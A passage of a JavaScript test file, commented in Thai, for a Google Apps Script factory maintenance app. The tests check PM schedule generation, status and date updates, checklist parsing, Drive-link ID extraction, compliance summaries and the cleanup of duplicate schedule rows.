  assert.strictEqual(o1.hours, 8);

  /* แถวเก่าที่ยังไม่ได้รัน upgradeSheet() — ไม่มีสองคอลัมน์นี้เลย
     ต้องไม่พัง และต้องถือว่าเป็น PM ตามรอบ ซึ่งเป็นของจริงของแถวเก่าทั้งหมด */
  /* ตัดคอลัมน์ที่ "เพิ่งมี" ออกให้ได้ชีตเก่าจริง ๆ — ห้ามใช้ H.length - n
     เพราะคอลัมน์ใหม่ (คำขอเลื่อน/อนุมัติ) ต่อท้ายอยู่ ถ้านับถอยหลังจะตัดผิดตัว */
  const OLD = H.slice(0, H.indexOf("ประเภทงาน"));
  const oldRow = OLD.map((h) => (h === "รหัส" ? "PM-9" : h === "สถานะ" ? "วางแผนไว้" : ""));
  const o2 = gas.pmObj_(oldRow, gas.pmIdx_(OLD));
  assert.strictEqual(o2.kind, "PM ตามรอบ", "แถวเก่าต้องถือเป็น PM ตามรอบ");
  assert.strictEqual(o2.hours, 0);

  // ── ออกตารางล่วงหน้า ต้องยกประเภท/ชั่วโมงจากชีตแผนมาด้วย ──
  gas.requireAuth_ = () => ({ name: "หัวหน้าเอ", role: "LEAD" });
  gas.assertKnownMachine_ = (m) => String(m);
  gas.writeAudit_ = () => {};
  gas.SpreadsheetApp = { flush: () => {} };
  /* pmBuildSchedule_ ถือล็อกตอนเขียนแล้ว กันสองคนกางตารางพร้อมกันแล้วเขียนทับกัน */
  gas.LockService = { getScriptLock: () => ({ waitLock: () => {}, releaseLock: () => {} }) };
  gas.readSheet_ = () => [{
    "เครื่องจักร": "Cut", "งาน PM": "ล้าง Cooling Tower", "รอบ (วัน)": 30,
    "ทำครั้งล่าสุด": "", "ผู้รับผิดชอบ": "ช่างชล", "ใช้งาน": "ใช่",
    "ประเภทงาน": "งานอาคาร", "ชั่วโมงที่วางแผน": 8,
  }];
  let written = null;
  gas.pmLockedYears_ = () => ({});
  gas.pmRows_ = () => ({ rows: [], head: H, sheet: {
    getLastRow: () => 1,
    getRange: () => ({ setValues: (v) => { written = v; } }),
  } });

  const res = gas.apiPmBuildSchedule("tok", 2);
  assert.ok(res.created > 0, "ต้องออกตารางได้");
  assert.strictEqual(written[0].length, H.length, "แถวที่เขียนต้องยาวเท่าหัวตาราง");
  assert.strictEqual(written[0][at("ประเภทงาน")], "งานอาคาร");
  assert.strictEqual(written[0][at("ชั่วโมงที่วางแผน")], 8);
}

/* ═══ แก้ประเภท/ชั่วโมงรายรายการ ═══ */
{
  const gas = {};
  vm.runInNewContext(fs.readFileSync("gas/Code.gs", "utf8"), gas);
  gas.Logger = { log: () => {} };
  gas.canonical_ = (v) => String(v || "");
  gas.Session = { getScriptTimeZone: () => "Asia/Bangkok" };
  gas.Utilities = {
    formatDate: (d) => {
      const p = (n) => String(n).padStart(2, "0");
      return `${d.getFullYear()}-${p(d.getMonth() + 1)}-${p(d.getDate())}`;
    },
    formatString: (f, y, m) => `${y}-${String(m).padStart(2, "0")}`,
  };
  gas.requireAuth_ = () => ({ name: "ช่างชล", role: "TECH" });
  gas.writeAudit_ = () => {};
  gas.SpreadsheetApp = { flush: () => {} };
  /* pmBuildSchedule_ ถือล็อกตอนเขียนแล้ว กันสองคนกางตารางพร้อมกันแล้วเขียนทับกัน */
  gas.LockService = { getScriptLock: () => ({ waitLock: () => {}, releaseLock: () => {} }) };

  const H = gas.PMCAL_HEAD;
  const makeSheet = (head) => {
    const hits = [];
    return { hits, sheet: {
      getRange: (r, c) => ({ setValue: (v) => hits.push([head[c - 1], v]) }),
    } };
  };

  // ── ชีตที่อัปเกรดแล้ว ──
  let m = makeSheet(H);
  gas.pmRows_ = () => ({ rows: [H.map(() => "")], head: H, sheet: m.sheet });
  gas.pmFindRow_ = () => 2;
  gas.apiPmUpdate("tok", "PM-1", { kind: "ติดตั้งใหม่", hours: 6 });
  assert.strictEqual(m.hits.filter((h) => h[0] === "ประเภทงาน")[0][1], "ติดตั้งใหม่");
  assert.strictEqual(m.hits.filter((h) => h[0] === "ชั่วโมงที่วางแผน")[0][1], 6);

  // ประเภทมั่ว ๆ ต้องไม่ผ่าน ไม่งั้นตัวกรองจะมีค่าที่ไม่มีใครเลือกได้โผล่ขึ้นมา
  assert.throws(() => gas.apiPmUpdate("tok", "PM-1", { kind: "งานมโน" }), /ประเภทงาน/);

  /* ── ชีตที่ยังไม่ได้อัปเกรด ──
     ต้องบันทึกสถานะได้ตามปกติ ไม่ใช่ล้มทั้งรายการเพราะไม่มีคอลัมน์ใหม่
     (getRange(row, 0) จะโยน error ถ้าไม่เช็ค index) */
  /* ตัดคอลัมน์ที่ "เพิ่งมี" ออกให้ได้ชีตเก่าจริง ๆ — ห้ามใช้ H.length - n
     เพราะคอลัมน์ใหม่ (คำขอเลื่อน/อนุมัติ) ต่อท้ายอยู่ ถ้านับถอยหลังจะตัดผิดตัว */
  const OLD = H.slice(0, H.indexOf("ประเภทงาน"));
  m = makeSheet(OLD);
  gas.pmRows_ = () => ({ rows: [OLD.map(() => "")], head: OLD, sheet: m.sheet });
  assert.doesNotThrow(() => gas.apiPmUpdate("tok", "PM-1", { status: "กำลังทำ", kind: "ปรับปรุง", hours: 4 }));
  assert.strictEqual(m.hits.filter((h) => h[0] === "สถานะ")[0][1], "กำลังทำ");
  assert.strictEqual(m.hits.filter((h) => h[0] === "ประเภทงาน").length, 0, "ไม่มีคอลัมน์ก็ต้องข้ามเงียบ ๆ");
}

/* ═══ วันที่ทำจริงของแผน PM: มีความหมายเฉพาะแถวที่ "เสร็จแล้ว" (เคสไทม์ไลน์ขึ้น "ทำ PM เสร็จ" ทั้งที่แถวนั้นยกเลิกไปแล้ว) ═══ */
{
  const gas = {};
  vm.runInNewContext(fs.readFileSync("gas/Code.gs", "utf8"), gas);
  const p2 = (n) => String(n).padStart(2, "0"), JJ = (o) => JSON.parse(JSON.stringify(o));
  Object.assign(gas, {
    Logger: { log: () => {} }, canonical_: (v) => String(v || ""), Session: { getScriptTimeZone: () => "Asia/Bangkok" },
    Utilities: { formatDate: (d, tz, f) => `${d.getFullYear()}-${p2(d.getMonth() + 1)}-${p2(d.getDate())}` + (f.includes("HH") ? ` ${p2(d.getHours())}:${p2(d.getMinutes())}` : ""), formatString: (f, y, m) => `${y}-${p2(m)}` },
    requireAuth_: () => ({ name: "ช่างชล", role: "TECH" }), writeAudit_: () => {}, SpreadsheetApp: { flush: () => {} }, LockService: { getScriptLock: () => ({ waitLock() {}, releaseLock() {} }) },
    rowsToObjects_: () => [], readCheckRange_: () => [], paramDefs_: () => ({}), mstatusSheet_: () => { throw new Error("no sheet"); },
  });
  const H = gas.PMCAL_HEAD, I = gas.pmIdx_(H), D = (d) => new Date(2026, 9, d);
  const mk = (id, planned, status, actual, extra) => { const r = H.map(() => ""); r[I["รหัส"]] = id; r[I["เครื่องจักร"]] = "M"; r[I["งาน PM"]] = "อัดจารบี"; r[I["วันที่วางแผน"]] = D(planned); r[I["สถานะ"]] = status; r[I["ผู้รับผิดชอบ"]] = "ช่างโฟร์"; if (actual) r[I["วันที่ทำจริง"]] = D(actual); Object.assign(r, extra || {}); return r; };

  // pmObj_: วันที่ทำจริงเฉพาะแถวที่เสร็จแล้ว
  assert.strictEqual(gas.pmObj_(mk("A", 25, "เสร็จแล้ว", 27), I).actual, "2026-10-27");
  ["ยกเลิก", "วางแผนไว้", "กำลังทำ", "เลื่อน", "รออนุมัติเลื่อน"].forEach((s) =>
    assert.strictEqual(gas.pmObj_(mk("B", 27, s, 27), I).actual, "", s + " + วันที่ค้างเก่า ต้องไม่นับเป็นทำจริง"));
  assert.strictEqual(gas.pmObj_(mk("C", 25, "เสร็จแล้ว", 0), I).actual, "", "เสร็จแล้วแต่ไม่มีวันที่ = ว่าง");

  // ไทม์ไลน์: ใบที่ยกเลิกพร้อมวันที่ค้าง ต้องไม่โผล่เป็น "ทำ PM เสร็จ"
  const reasonCol = I["เหตุผลที่เลื่อน"];
  const rows = [
    mk("PM-1", 27, "ยกเลิก", 27, { [reasonCol]: "ปิดสายการผลิต (ยกเลิกโดย ช่างโฟร์)" }),   // ยกเลิกแต่มีวันที่ทำจริงค้างอยู่
    mk("PM-2", 25, "เสร็จแล้ว", 27),                                                         // ทำจริงวันที่ 27 ทั้งที่วางแผน 25
    mk("PM-3", 26, "วางแผนไว้", 0),
    mk("PM-4", 27, "เสร็จแล้ว", 27),                                                         // ทำตรงวัน → ไม่ต้องมีหมายเหตุ "วางแผนไว้"
  ];
  gas.pmRows_ = () => ({ rows, head: H });
  const ev = JJ(gas.apiTimeline("t", "M", "2026-10-23", "2026-10-27").events.filter((e) => e.kind === "pm"));
  const done = ev.filter((e) => /^ทำ PM เสร็จ/.test(e.title)), plan = ev.filter((e) => /^PM ตามแผน/.test(e.title));
  assert.deepStrictEqual(done.map((e) => e.ref).sort(), ["PM-2", "PM-4"], "เฉพาะแถวที่เสร็จแล้วจริง (PM-1 ยกเลิกแล้ว ต้องไม่ขึ้น)");
  assert.strictEqual(done.find((e) => e.ref === "PM-2").detail, "ช่างโฟร์ · วางแผนไว้ 2026-10-25", "ทำคนละวันกับแผน บอกวันที่วางแผนไว้");
  assert.strictEqual(done.find((e) => e.ref === "PM-4").detail, "ช่างโฟร์", "ทำตรงวันแผนไม่ต้องบอกซ้ำ");
  assert.deepStrictEqual(plan.map((e) => e.ref).sort(), ["PM-1", "PM-3"], "แถวที่เสร็จแล้วไม่ขึ้นเป็น PM ตามแผนซ้ำ");
  assert.strictEqual(plan.find((e) => e.ref === "PM-1").detail, "ยกเลิก · ช่างโฟร์ · ปิดสายการผลิต (ยกเลิกโดย ช่างโฟร์)", "ยกเลิกแสดงเหตุผลที่บันทึกไว้");
  assert.strictEqual(plan.find((e) => e.ref === "PM-3").detail, "วางแผนไว้ · ช่างโฟร์");

  // apiPmUpdate: ย้อนจากเสร็จแล้ว = ล้างวันที่ทำจริง · กดเสร็จอีกครั้ง = ใส่วันนี้ ไม่ใช่วันที่เก่า
  const hits = [], stub = (row) => { hits.length = 0; gas.pmRows_ = () => ({ rows: [row], head: H, sheet: { getRange: (r, c) => ({ setValue: (v) => hits.push([H[c - 1], v]) }) } }); gas.pmFindRow_ = () => 2; };
  const actualHits = () => hits.filter((h) => h[0] === "วันที่ทำจริง");
  stub(mk("U1", 25, "เสร็จแล้ว", 27));
  gas.apiPmUpdate("tok", "U1", { status: "วางแผนไว้" });
  assert.deepStrictEqual(JJ(actualHits()), [["วันที่ทำจริง", ""]], "ย้อนสถานะต้องล้างวันที่ทำจริง");
  stub(mk("U2", 25, "วางแผนไว้", 27));
  gas.apiPmUpdate("tok", "U2", { status: "กำลังทำ" });
  assert.deepStrictEqual(JJ(actualHits()), [["วันที่ทำจริง", ""]], "วันที่ค้างเก่าของแถวที่ไม่ได้เสร็จ ล้างเมื่อแตะสถานะ");
  stub(mk("U3", 25, "วางแผนไว้", 0));
  gas.apiPmUpdate("tok", "U3", { status: "กำลังทำ" });
  assert.strictEqual(actualHits().length, 0, "ไม่มีวันที่ค้างก็ไม่ต้องแตะช่อง");
  stub(mk("U4", 25, "เสร็จแล้ว", 27));
  gas.apiPmUpdate("tok", "U4", { status: "เสร็จแล้ว" });
  assert.strictEqual(actualHits().length, 0, "บันทึกซ้ำเป็นเสร็จแล้ว ไม่แตะวันที่เดิม");
  stub(mk("U5", 25, "วางแผนไว้", 0));
  gas.apiPmUpdate("tok", "U5", { status: "เสร็จแล้ว", actual: "2026-10-26" });
  assert.deepStrictEqual(actualHits().map((h) => h[1] !== "" && h[1].toISOString().slice(0, 10)), ["2026-10-26"], "ระบุวันที่ทำจริงเอง = ใช้วันนั้น ไม่ล้าง");
  stub(mk("U6", 25, "วางแผนไว้", 27));
  gas.apiPmUpdate("tok", "U6", { status: "กำลังทำ", actual: "2026-10-26" });
  assert.ok(actualHits().every((h) => h[1] !== ""), "ถ้าส่งวันที่ทำจริงมาเอง ไม่ล้างทับ");

  // ปลายทาง: PM ไม่มีเวลา → "ทั้งวัน"
  const appT = fs.readFileSync("gas/app.html", "utf8");
  assert.ok(appT.includes('x.kind === "pm" ? tt("ทั้งวัน", "All day") : time'), "แถว PM แสดง 'ทั้งวัน' ไม่ใช่ 00:00 ที่ไม่จริง");
}

/* ═══ หัวข้อตรวจในใบงาน PM ═══ */
{
  const gas = {};
  vm.runInNewContext(fs.readFileSync("gas/Code.gs", "utf8"), gas);
  const NL = String.fromCharCode(10);

  const p1 = gas.parseChecklist_([
    "ตรวจระดับน้ำมันเกียร์ | อยู่ระหว่างขีด MIN–MAX",
    "  อัดจาระบีแบริ่ง  ",
    "",
    "วัดอุณหภูมิ | ไม่เกิน 70 °C",
    "",
  ].join(NL));
  assert.strictEqual(p1.length, 3, "บรรทัดว่างต้องถูกตัดทิ้ง");
  assert.strictEqual(p1[0].text, "ตรวจระดับน้ำมันเกียร์");
  assert.strictEqual(p1[0].spec, "อยู่ระหว่างขีด MIN–MAX");
  assert.strictEqual(p1[1].text, "อัดจาระบีแบริ่ง", "ต้องตัดช่องว่างหัวท้าย");
  assert.strictEqual(p1[1].spec, "", "ไม่ใส่เกณฑ์ก็ต้องได้หัวข้อเปล่า ไม่ใช่ undefined");

  // ขึ้นบรรทัดแบบ Windows ที่ติดมาจากการก๊อปจาก Excel ต้องอ่านได้เหมือนกัน
  assert.strictEqual(gas.parseChecklist_(["ก | 1", "ข | 2"].join(String.fromCharCode(13,10))).length, 2);

  // มี | หลายตัว — ตัวแรกเท่านั้นที่เป็นตัวแบ่ง ที่เหลือเป็นส่วนหนึ่งของเกณฑ์
  const p2 = gas.parseChecklist_("วัดค่า | 6-8 bar | เช็คทุกกะ");
  assert.strictEqual(p2[0].text, "วัดค่า");
  assert.strictEqual(p2[0].spec, "6-8 bar | เช็คทุกกะ");

  assert.strictEqual(gas.parseChecklist_("").length, 0);
  assert.strictEqual(gas.parseChecklist_(null).length, 0);
}

/* ═══ รหัสไฟล์/โฟลเดอร์ที่คนวางมาเป็นลิงก์ ═══
   บั๊กจริงจากหน้างาน — แจ้งซ่อมพร้อมรูปแล้วขึ้น
   "Exception: รหัสไฟล์หรือโฟลเดอร์ไม่ถูกต้อง: 1Pxv...?usp=drive_link"
   แล้วใบแจ้งซ่อมหายไปทั้งใบ                                              */
{
  const gas = {};
  vm.runInNewContext(fs.readFileSync("gas/Code.gs", "utf8"), gas);
  const ID = "1AbCdEfGhIjKlMnOpQrStUvWxYz012345";

  assert.strictEqual(gas.driveId_(ID + "?usp=drive_link"), ID, "ค่าที่เจอจริงเมื่อวาน");
  assert.strictEqual(gas.driveId_(ID + "?usp=sharing"), ID);
  assert.strictEqual(gas.driveId_("https://drive.google.com/drive/folders/" + ID + "?usp=sharing"), ID);
  assert.strictEqual(gas.driveId_("  " + ID + "  "), ID, "ช่องว่างหัวท้ายจากการก๊อป");
  assert.strictEqual(gas.driveId_(ID), ID, "รหัสเปล่าต้องไม่ถูกแก้");

  const SID = "1BxiMVs0XRA5nFMdKvBdBZjgmUUqptlbs74OgvE2upms";
  assert.strictEqual(
    gas.driveId_("https://docs.google.com/spreadsheets/d/" + SID + "/edit#gid=0"), SID,
    "ลิงก์ชีตต้องได้รหัสชีต ไม่ใช่คำว่า spreadsheets");

  assert.strictEqual(gas.driveId_(""), "");
  assert.strictEqual(gas.driveId_(null), "");
  assert.strictEqual(gas.driveId_(undefined), "");
}

/* ═══ งาน PM แยกจากใบแจ้งซ่อม ═══ */
{
  const src = fs.readFileSync("gas/Code.gs", "utf8");
  // ตัวออกใบ PM อัตโนมัติถูกถอดออกแล้ว — ถ้าใครเผลอใส่กลับมา เทสต์นี้จะจับได้
  assert.ok(!/function generatePMTickets/.test(src), "ต้องไม่มีตัวออกใบ PM อัตโนมัติอีก");
  assert.ok(!/function apiGeneratePM/.test(src));
  /* appendTicket_ ต้องปรากฏแค่ 2 ที่ — ตัวฟังก์ชันเอง กับการเรียกใน apiCreateTicket
     มากกว่านี้แปลว่ามีทางอื่นแอบสร้างใบแจ้งซ่อมได้อีก */
  assert.strictEqual(src.split("appendTicket_(").length - 1, 2,
    "มีทางเดียวที่สร้างใบแจ้งซ่อมได้");

  const gas = {};
  vm.runInNewContext(src, gas);
  gas.Session = { getScriptTimeZone: () => "Asia/Bangkok" };
  gas.Utilities = { formatDate: (d) => {
    const p = (n) => String(n).padStart(2, "0");
    return `${d.getFullYear()}-${p(d.getMonth() + 1)}-${p(d.getDate())}`;
  } };

  assert.strictEqual(gas.thMonthLabel_("2026-09"), "ก.ย. 2569");
  assert.strictEqual(gas.thMonthLabel_("2026-01"), "ม.ค. 2569");
  assert.strictEqual(gas.thMonthLabel_("อะไรก็ไม่รู้"), "อะไรก็ไม่รู้", "รูปแบบผิดต้องไม่พัง");

  /* Compliance นับเฉพาะที่เสร็จ "ไม่เกินวันที่วางไว้"
     ทำช้ากว่าแผนถือว่าเสร็จ แต่ไม่ได้คะแนน ไม่งั้นเลื่อนแล้วทำก็ยังได้ 100% ตลอด */
  const sm = gas.pmSummarize_([
    { status: "เสร็จแล้ว", planned: "2026-09-04", actual: "2026-09-04", hours: 4 },
    { status: "เสร็จแล้ว", planned: "2026-09-10", actual: "2026-09-14", hours: 2 },
    { status: "เลื่อน",    planned: "2026-09-15", actual: "",           hours: 8 },
    { status: "วางแผนไว้", planned: "1990-01-01", actual: "",           hours: 16 },
    { status: "ยกเลิก",    planned: "2026-09-20", actual: "",           hours: 99 },
  ]);
  assert.strictEqual(sm.total, 4, "รายการที่ยกเลิกไม่นับ");
  assert.strictEqual(sm.done, 2);
  assert.strictEqual(sm.moved, 1);
  assert.strictEqual(sm.overdue, 1, "เลยวันวางแผนและยังไม่ได้ทำ");
  assert.strictEqual(sm.hours, 30, "ชั่วโมงต้องไม่รวมรายการที่ยกเลิก");
  assert.strictEqual(sm.compliance, 25, "เสร็จตรงเวลา 1 จาก 4 = 25%");

  assert.strictEqual(gas.pmSummarize_([]).compliance, null, "ไม่มีรายการต้องคืน null ไม่ใช่ 0%");
}

/* ═══ ชื่อไทยใน token ต้องไม่กลายเป็น ?????? ═══
   เจอจากเอกสาร FM-MT-06 จริงที่ขึ้นว่า "โดย ??????"
   base64EncodeWebSafe(string) แบบไม่ใส่ charset แปลงอักษรไทยเป็น "?" ทุกตัว
   ชื่อผู้แก้ในชีต Audit ก็มาจาก token ตัวนี้ จึงเสียหายไปด้วยทั้งหมด            */
{
  const src = fs.readFileSync("gas/Code.gs", "utf8");
  const i = src.indexOf("function signUser_");
  const body = src.slice(i, i + 500);
  assert.ok(/base64EncodeWebSafe\([\s\S]*Utilities\.Charset\.UTF_8/.test(body),
    "signUser_ ต้องระบุ Charset.UTF_8 ไม่งั้นชื่อไทยกลายเป็น ??????");

  // จำลองพฤติกรรมของทั้งสองแบบให้เห็นว่าต่างกันจริง
  const thai = "ช่างตั้ม";
  const utf8 = Buffer.from(thai, "utf8").toString("base64");
  const ascii = Buffer.from(thai, "ascii").toString("base64");
  assert.strictEqual(Buffer.from(utf8, "base64").toString("utf8"), thai);
  assert.notStrictEqual(Buffer.from(ascii, "base64").toString("utf8"), thai,
    "ถอดจากชุดอักขระผิดต้องได้ชื่อที่ไม่ตรง");
}

/* ═══ กางตาราง PM — งานรอบสั้นต้องไม่ท่วมปฏิทิน ═══
   เจอจริง: "Air compresser 100hp ทำความสะอาดฟิวเตอร์" รอบ 1 วัน
   กางลง 12 เดือน = ~365 แถวของงานเดียว รายงานทั้งหน้ากลายเป็นบรรทัดซ้ำ      */
{
  const gas = {};
  vm.runInNewContext(fs.readFileSync("gas/Code.gs", "utf8"), gas);
  gas.Logger = { log: () => {} };
  gas.writeAudit_ = () => {};
  gas.canonical_ = (v) => String(v || "");
  gas.SpreadsheetApp = { flush: () => {} };
  /* pmBuildSchedule_ ถือล็อกตอนเขียนแล้ว กันสองคนกางตารางพร้อมกันแล้วเขียนทับกัน */
  gas.LockService = { getScriptLock: () => ({ waitLock: () => {}, releaseLock: () => {} }) };
  gas.cfg_ = (k, d) => d;
  gas.Session = { getScriptTimeZone: () => "Asia/Bangkok" };
  gas.Utilities = { formatDate: (d) => {
    const p = (n) => String(n).padStart(2, "0");
    return `${d.getFullYear()}-${p(d.getMonth() + 1)}-${p(d.getDate())}`;
  } };
  gas.assertKnownMachine_ = (m) => {
    if (String(m).indexOf("ไม่มี") > -1) throw new Error("ไม่อยู่ในทะเบียน");
    return String(m);
  };
  gas.readSheet_ = () => [
    { "เครื่องจักร": "Air compresser 100hp", "งาน PM": "ทำความสะอาดฟิวเตอร์",
      "รอบ (วัน)": 1, "ใช้งาน": "ใช่" },
    { "เครื่องจักร": "Extrusion 3 - 110", "งาน PM": "เปลี่ยนน้ำมันเกียร์",
      "รอบ (วัน)": 90, "ใช้งาน": "ใช่", "ชั่วโมงที่วางแผน": 4 },
    { "เครื่องจักร": "เครื่องที่ไม่มีในทะเบียน", "งาน PM": "อะไรสักอย่าง",
      "รอบ (วัน)": 30, "ใช้งาน": "ใช่" },
    { "เครื่องจักร": "UV 2", "งาน PM": "ยังไม่ใส่รอบ", "รอบ (วัน)": 0, "ใช้งาน": "ใช่" },
  ];
  let written = 0;
  gas.pmLockedYears_ = () => ({});
  gas.pmRows_ = () => ({ rows: [], head: gas.PMCAL_HEAD, sheet: {
    getLastRow: () => 1,
    getRange: () => ({ setValues: (v) => { written = v.length; } }),
  } });

  const r = gas.pmBuildSchedule_(12, "ทดสอบ");
  assert.ok(r.created > 0 && r.created < 20, "รอบ 90 วัน / 12 เดือน ต้องได้ไม่กี่ครั้ง");
  assert.strictEqual(r.created, written);
  assert.strictEqual(r.skipped.length, 3, "ต้องข้าม 3 แผนและบอกเหตุผลทุกอัน");

  const why = r.skipped.join(" ");
  assert.ok(/รอบ 1 วัน สั้นกว่า/.test(why), "งานรายวันต้องถูกข้ามพร้อมเหตุผล");
  assert.ok(/ชื่อเครื่องไม่ตรงทะเบียน/.test(why), "เดิมข้ามเงียบ ๆ จนหาไม่เจอว่าหายไปไหน");
  assert.ok(/ยังไม่ได้ใส่รอบ/.test(why));

  // ไม่มีแผนเลยต้องคืนรูปแบบเดียวกัน ไม่ใช่ตัวเลขเปล่า ไม่งั้นผู้เรียกอ่าน .skipped แล้วพัง
  gas.readSheet_ = () => [];
  const empty = gas.pmBuildSchedule_(12);
  assert.strictEqual(empty.created, 0);
  assert.strictEqual(empty.skipped.length, 0);
}

/* ═══ กางตาราง PM รายวัน — ต้องไม่เปิดแผนรายสัปดาห์ซ้อนกันทีละวัน ═══
   เจอจริง: ทริกเกอร์ extendPmSchedule รันทุกเช้า แผนที่ "ทำครั้งล่าสุด" ว่าง (หรือเก่ากว่ารอบ)
   ถูกเริ่มนับใหม่จาก "วันนี้" ทุกครั้ง ข้ามได้เฉพาะวันที่ซ้ำเป๊ะ จึงได้ชุดรายสัปดาห์ใหม่ทุกวัน
   (1,8,15… แล้ว 2,9,16… แล้ว 3,10,17…) ปฏิทินเลยมีงานเดียวกันติดกันหลายวัน            */
{
  const RealDate = Date;
  const bangkok = (d) => { const p = (n) => String(n).padStart(2, "0"); return `${d.getFullYear()}-${p(d.getMonth() + 1)}-${p(d.getDate())}`; };
  function simulate(planRow, days, onDay) {
    let now = new RealDate(2026, 9, 1, 6, 0, 0);
    class FakeDate extends RealDate {
      constructor(...a) { if (a.length) super(...a); else super(now.getTime()); }
      static now() { return now.getTime(); }
    }
    const gas = { Date: FakeDate };
    vm.runInNewContext(fs.readFileSync("gas/Code.gs", "utf8"), gas);
    Object.assign(gas, {
      Logger: { log() {} }, writeAudit_() {}, canonical_: (v) => String(v || ""), SpreadsheetApp: { flush() {} },
      LockService: { getScriptLock: () => ({ waitLock() {}, releaseLock() {} }) }, cfg_: (k, d) => d,
      Session: { getScriptTimeZone: () => "Asia/Bangkok" }, Utilities: { formatDate: bangkok }, assertKnownMachine_: (m) => String(m),
      readSheet_: () => [planRow],
    });
    const rows = [], head = gas.PMCAL_HEAD;
    gas.pmLockedYears_ = () => ({});
    gas.pmRows_ = () => ({ rows: rows.map((r) => r.slice()), head, sheet: {
      getLastRow: () => rows.length + 1, getRange: () => ({ setValues: (v) => v.forEach((x) => rows.push(x)) }) } });
    for (let d = 0; d < days; d++) {
      gas.pmBuildSchedule_(3, "t");
      if (onDay) onDay(d, rows, planRow, head, now);
      now = new RealDate(now.getTime() + 864e5);
    }
    return rows.map((r) => bangkok(r[head.indexOf("วันที่วางแผน")])).sort();
  }
  /* ห่างกันต่ำสุดกี่วันระหว่างสองครั้งติดกันของงานเดียวกัน */
  const minGap = (days) => days.slice(1).reduce((m, d, i) => Math.min(m, (new RealDate(d) - new RealDate(days[i])) / 864e5), 1e9);
  const weekly = { "เครื่องจักร": "M1", "งาน PM": "ตรวจ", "รอบ (วัน)": 7, "ใช้งาน": "ใช่" };

  // 1) ทำครั้งล่าสุดว่าง · รันทุกเช้าหลายวัน → ต้องยังห่างกัน 7 วันเสมอ และไม่เพิ่มแถวหลังวันแรก
  const once = simulate({ ...weekly }, 1), many = simulate({ ...weekly }, 10);
  assert.strictEqual(minGap(many), 7, "แผนรายสัปดาห์ต้องห่างกัน 7 วัน ไม่ใช่ติดกันทีละวัน");
  assert.ok(many.length <= once.length + 2, "รันซ้ำ 10 เช้าเพิ่มได้แค่ปลายขอบฟ้าที่ขยับตามวัน ไม่ใช่ชุดใหม่ทั้งชุด");

  // 2) ทำครั้งล่าสุดเก่ากว่ารอบ (ค้างมานาน) ก็ต้องไม่เปิดชุดใหม่ทุกวัน
  const stale = simulate({ ...weekly, "ทำครั้งล่าสุด": new RealDate(2026, 7, 1) }, 10);
  assert.strictEqual(minGap(stale), 7);

  // 3) ทำเสร็จก่อนกำหนด (ทำครั้งล่าสุดขยับ) → ชุดเดิมต้องไม่ถูกเปิดซ้อนอีกชุดข้างกัน
  const early = simulate({ ...weekly }, 12, (d, rows, plan, head, now) => { if (d === 2) plan["ทำครั้งล่าสุด"] = new RealDate(now.getTime()); });
  assert.ok(minGap(early) >= 7, "ทำเสร็จก่อนกำหนดแล้วห้ามมีงานเดียวกันซ้อนกันภายใน 7 วัน");
}

/* ═══ ล้างงาน PM ที่ซ้อนวันอยู่แล้วในชีต (ผลจากบั๊กกางตารางข้างบน) ═══ */
{
  const RealDate = Date;
  const now = new RealDate(2026, 9, 1, 6, 0, 0);
  class FakeDate extends RealDate { constructor(...a) { if (a.length) super(...a); else super(now.getTime()); } static now() { return now.getTime(); } }
  const gas = { Date: FakeDate };
  vm.runInNewContext(fs.readFileSync("gas/Code.gs", "utf8"), gas);
  const p2 = (n) => String(n).padStart(2, "0"), key = (d) => `${d.getFullYear()}-${p2(d.getMonth() + 1)}-${p2(d.getDate())}`;
  const head = gas.PMCAL_HEAD, ix = (h) => head.indexOf(h);
  const mkRow = (id, task, day, extra = {}) => { const r = head.map(() => ""); r[ix("รหัส")] = id; r[ix("เครื่องจักร")] = "M1"; r[ix("งาน PM")] = task;
    r[ix("วันที่วางแผน")] = new RealDate(2026, 9, day); r[ix("สถานะ")] = gas.PM_PLANNED; Object.entries(extra).forEach(([k, v]) => { r[ix(k)] = v; }); return r; };
  // ตรวจ (รอบ 7) = ชุดซ้อนวัน 1,2,3 → ควรเหลือ 1,8,15 · ล้างแผน (รอบ 30) มี 5 กับ 35 ไม่ซ้อนไม่แตะ
  let rows = [mkRow("PM-1", "ตรวจ", 1), mkRow("PM-2", "ตรวจ", 2), mkRow("PM-3", "ตรวจ", 3), mkRow("PM-4", "ตรวจ", 8), mkRow("PM-5", "ตรวจ", 9), mkRow("PM-6", "ตรวจ", 15),
    mkRow("PM-7", "ตรวจ", 16, { "เลขที่ใบแจ้งซ่อม": "T-9" }), mkRow("PM-8", "ล้าง", 5), mkRow("PM-9", "ล้าง", 35)];
  let deleted = [];
  Object.assign(gas, { Logger: { log() {} }, writeAudit_() {}, canonical_: (v) => String(v || ""), SpreadsheetApp: { flush() {} }, clearCache() {},
    LockService: { getScriptLock: () => ({ waitLock() {}, releaseLock() {} }) }, cfg_: (k, d) => d, Session: { getScriptTimeZone: () => "Asia/Bangkok" },
    Utilities: { formatDate: (d) => key(d) }, requireAuth_: () => ({ name: "t" }), pmLockedYears_: () => ({}),
    readSheet_: () => [{ "เครื่องจักร": "M1", "งาน PM": "ตรวจ", "รอบ (วัน)": 7, "ใช้งาน": "ใช่" }, { "เครื่องจักร": "M1", "งาน PM": "ล้าง", "รอบ (วัน)": 30, "ใช้งาน": "ใช่" }] });
  gas.pmRows_ = () => ({ rows: rows.map((r) => r.slice()), head, sheet: { deleteRow: (n) => { deleted.push(rows[n - 2][ix("รหัส")]); rows.splice(n - 2, 1); } } });

  const prev = gas.apiPmCleanOverlap("tok", false);
  assert.strictEqual(prev.dropped, 3, "ตัวอย่างต้องนับ PM-2, PM-3, PM-5 (ที่มีใบแจ้งซ่อมผูกแล้ว PM-7 ห้ามนับ)");
  assert.strictEqual(deleted.length, 0, "โหมดดูตัวอย่างห้ามลบ");
  const res = gas.apiPmCleanOverlap("tok", true);
  assert.deepStrictEqual(deleted.sort(), ["PM-2", "PM-3", "PM-5"]);
  assert.strictEqual(res.dropped, 3);
  assert.ok(rows.some((r) => r[ix("รหัส")] === "PM-7"), "ครั้งที่ผูกใบแจ้งซ่อมแล้วต้องอยู่");
  assert.ok(["PM-8", "PM-9"].every((id) => rows.some((r) => r[ix("รหัส")] === id)), "แผนที่ไม่ซ้อนห้ามแตะ");
  assert.strictEqual(gas.apiPmCleanOverlap("tok", true).dropped, 0, "รันซ้ำต้องไม่ลบอะไรเพิ่ม");
  const app = fs.readFileSync("gas/app.html", "utf8"), idx = fs.readFileSync("gas/index.html", "utf8");
